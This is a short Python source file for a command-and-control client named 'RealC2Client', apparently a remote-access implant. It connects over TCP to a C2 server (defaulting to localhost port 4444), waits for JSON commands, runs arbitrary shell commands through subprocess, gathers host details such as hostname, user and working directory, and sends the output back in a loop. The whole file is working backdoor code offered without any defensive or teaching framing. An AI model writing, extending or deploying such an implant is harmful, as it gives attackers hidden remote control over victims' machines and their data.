#!/usr/bin/env python3
import socket
import json
import subprocess
import os
import platform
from datetime import datetime

class RealC2Client:
    def __init__(self, server_host='localhost', server_port=4444):
        self.server_host = server_host
        self.server_port = server_port
        
    def connect_to_server(self):
        try:
            self.socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.socket.connect((self.server_host, self.server_port))
            print(f"✅ Connected to C2 server at {self.server_host}:{self.server_port}")
            print("📡 Waiting for commands...")
            self.communicate()
        except Exception as e:
            print(f"❌ Connection failed: {e}")

    def communicate(self):
        while True:
            try:
                # Receive command from server
                command_data = self.receive_json()
                if command_data and command_data.get('type') == 'command':
                    command = command_data.get('command', '')
                    print(f"🎯 Received command: {command}")
                    
                    # Execute command
                    result = self.execute_command(command)
                    
                    # Send result back
                    self.send_json(result)
                    
            except Exception as e:
                print(f"❌ Error: {e}")
                break

    def execute_command(self, command):
        try:
            if command == 'systeminfo':
                output = self.get_system_info()
            elif command == 'whoami':
                output = subprocess.getoutput('whoami')
            elif command == 'pwd':
                output = os.getcwd()
            elif command.startswith('shell '):
                cmd = command[6:]
                output = subprocess.getoutput(cmd)
            else:
                output = f"Executed: {command}"

            return {
                'type': 'command_result',
                'command': command,
                'output': output,
                'timestamp': datetime.now().isoformat()
            }
        except Exception as e:
            return {
                'type': 'error',
                'message': f"Command failed: {str(e)}"
            }

    def get_system_info(self):
        return f"""
System: {platform.system()} {platform.release()}
Hostname: {platform.node()}
User: {os.getenv('USER')}
Directory: {os.getcwd()}
        """.strip()

    def send_json(self, data):
        json_data = json.dumps(data).encode('utf-8')
        self.socket.send(len(json_data).to_bytes(4, byteorder='big'))
        self.socket.send(json_data)

    def receive_json(self):
        try:
            length_data = self.socket.recv(4)
            if not length_data:
                return None
            data_length = int.from_bytes(length_data, byteorder='big')
            
            chunks = []
            bytes_received = 0
            while bytes_received < data_length:
                chunk = self.socket.recv(min(4096, data_length - bytes_received))
                if not chunk:
                    return None
                chunks.append(chunk)
                bytes_received += len(chunk)
                
            return json.loads(b''.join(chunks).decode('utf-8'))
        except:
            return None

if __name__ == "__main__":
    client = RealC2Client('localhost', 4444)
    client.connect_to_server()